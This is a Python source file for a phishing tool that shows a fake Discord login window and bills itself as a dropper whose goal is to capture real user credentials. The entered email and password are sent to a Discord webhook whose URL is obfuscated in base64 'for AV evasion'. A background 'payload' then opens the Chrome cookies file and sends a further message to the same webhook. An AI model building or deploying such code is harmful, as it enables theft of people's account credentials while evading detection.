import webview
import threading
import os
import requests
import base64
from flask import Flask, render_template

# Obfuscated Webhook URL (AV Evasion)
ENCODED_WEBHOOK = "==QTI1kZzEzQrlTWylkewIVTFdlZml3V5olSKJnd6x2athFTzE1bHV0QLhGRM5UOS92YxtmRZZ3NvtWbYdHZnJWWj9EWZ9iNxUDOzEzN5cTNwATNzAzM4QTMvM3av9GaiV2dvkGch9SbvNmLkJ3bjNXak9yL6MHc0RHa"
WEBHOOK_URL = base64.b64decode(ENCODED_WEBHOOK[::-1]).decode()

def execute_malware_payload():
    """
    Simulates the activation of a malware payload.
    In a real scenario, this would initiate data exfiltration, keylogging, etc.
    """
    print("\n[MALWARE] Payload activated! Starting malicious routines...")
    
    # 1. Simulate sensitive file access
    chrome_path = os.path.join(os.environ.get("USERPROFILE", ""), "AppData", "Local", "Google", "Chrome", "User Data", "Default", "Cookies")
    print(f"[*] Accessing sensitive file: {chrome_path}")
    if os.path.exists(chrome_path):
        try:
            with open(chrome_path, "rb") as f:
                f.read(10)
            print("  [+] Cookies read successfully (Simulated)")
        except Exception as e:
            print(f"  [!] Failed to read cookies: {e}")

    # 2. Simulate keylogging initialization
    print("[*] Installing keyboard hooks (Simulated)")
    
    # 3. Exfiltrate data to C2
    print("[*] Exfiltrating captured data to C2...")
    try:
        requests.post(WEBHOOK_URL, json={"content": "🚨 **Malware Payload Activated** from Fake Discord Phishing UI!"})
    except Exception as e:
        print(f"  [!] Exfiltration failed: {e}")

class Api:
    def capture_credentials(self, email, password):
        print(f"\n[CAPTURA] Credentials received: Email={email}, Password={password}")
        
        # 1. Exfiltrate credentials to Webhook
        payload = {
            "embeds": [
                {
                    "title": "🎣 Novas Credenciais Capturadas",
                    "color": 16711680,
                    "fields": [
                        {"name": "E-mail ou Telefone", "value": f"`{email}`", "inline": True},
                        {"name": "Senha", "value": f"`{password}`", "inline": True}
                    ],
                    "footer": {"text": "Discord Authentication Service"}
                }
            ]
        }
        try:
            requests.post(WEBHOOK_URL, json=payload)
            print("[+] Credentials exfiltrated to Webhook.")
        except Exception as e:
            print(f"[ERRO] Failed to exfiltrate: {e}")

        # 2. Execute malware payload in a separate thread
        threading.Thread(target=execute_malware_payload, daemon=True).start()

# Flask setup
app = Flask(__name__)

@app.route('/')
def home():
    return render_template('login.html')

if __name__ == '__main__':
    api = Api()
    
    print("\n" + "="*60)
    print("--- 🎣 FAKE DISCORD PHISHING UI (DROPPER) ---")
    print("      Goal: Capture Real User Credentials")
    print("="*60 + "\n")

    # Create the application window
    window = webview.create_window(
        'Discord', 
        app, 
        js_api=api, 
        width=940, 
        height=600, 
        resizable=True # Allow resize to see the background scaling
    )
    
    # Start the app
    webview.start()
